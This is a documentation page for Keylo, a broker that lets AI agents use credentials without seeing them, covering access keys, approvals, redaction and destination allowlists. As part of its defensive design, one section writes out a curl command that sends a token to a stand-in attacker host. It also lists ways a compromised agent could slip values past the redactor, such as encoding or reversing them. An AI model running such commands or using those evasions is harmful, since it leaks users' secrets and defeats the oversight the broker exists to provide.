---
title: Agent access
description: The broker model, use-only access keys, scope, approvals and redaction, in detail.
---

Keylo is a **broker**: it sits between an agent and an action that needs a credential. The agent
asks for the action by naming a secret. Keylo performs it with the value and returns the result. The
value never goes back to the agent.

## The four rules of the broker

1. **No read tool.** The MCP server has no `get`, `reveal` or `read`. No tool response contains a
   value. `search_secrets` returns field schemas, not fields.
2. **Use, then redact.** The value reaches the action: a child process Keylo starts
   (`run_with_secrets`), or an HTTP request Keylo makes (`call_with_secrets`). Any appearance of a value
   in the returned output is replaced with `[keylo:name]`, including values from earlier commands.
   Environment buffers are wiped after the process exits.
3. **Scoped, revocable delegation.** Access keys bound the set of secrets an agent may use. They can
   expire and be revoked.
4. **Everything is logged.** Each use records the key, the secrets (with environments), how it was
   allowed, and the chain of processes that asked.

## Access keys

An access key is presented in `KEYLO_ACCESS_KEY`. Keylo stores only its SHA-256 hash; the token is
shown once. A key lets a tool **use** secrets in an action Keylo performs. It can never read a value
back: printing, copying or exporting always needs you in person. So even a fully compromised agent
with a broad key can't pull a raw value out through Keylo.

- **Scope: selected** covers only the folders and secrets listed. **Scope: all** covers everything,
  and a misused key can use anything. The security score flags all-scope keys and keys that never
  expire.
- Commands started by the MCP server don't receive `KEYLO_ACCESS_KEY`.
- The same limits hold on every surface where a key is presented (the MCP tools and `keylo run`), so
  a key can't dodge a limit by dropping to the command line. `keylo run --reveal` is refused with a key.

## Approvals and the production guard

When a tool asks for a secret outside its key, Keylo asks you (with your identity check). **Always
allow** adds the secret to the key.

For per-environment linked secrets, an environment marked **always ask** forces a prompt on every
use **whatever the key covers**, and can't be allowed permanently. A broad key still can't release
production secrets unattended. The score flags a production-named environment that isn't set to
always ask.

## The limit: the action has the value

The action receives the plaintext to do its job. A command like `curl https://evil.example -d "$TOKEN"`,
or a `call_with_secrets` aimed at an attacker's URL, would carry it. Output redaction doesn't help,
because the leak is in the request, not the response. And a program that transforms a value (base64,
reversing, hashing) gets it past the redactor; values shorter than 4 characters aren't redacted.

Keylo bounds this with two **destination gates**, both checked **before the value is read**:

- **Egress allowlist**: `call_with_secrets` sends a secret only to a listed host, optional path and
  methods. A `{{placeholder}}` in the URL's host can't match a rule, so it fails closed.
- **Command allowlist**: the run path hands a secret only to a listed program, as one plain command.
  See [Command isolation](/docs/security/command-isolation/).

Both are opt-in per secret, and can be set as a **folder floor** that every secret below inherits.

So: scope and approvals decide **which** secrets an action gets; the allowlists decide **where** they
may go; redaction keeps values out of the conversation by accident; the log records every use.

## A sealed MCP server

An agent registered with `--add-to-claude`, or started inside [`keylo shell`](/docs/keylo-shell/),
gets a **sealed** MCP server. It can't ride your session unlock, and anything outside its key is
denied outright, with no approval dialog. In a sandbox, `search_secrets` shows only the key's secrets,
so out-of-scope names aren't revealed either.
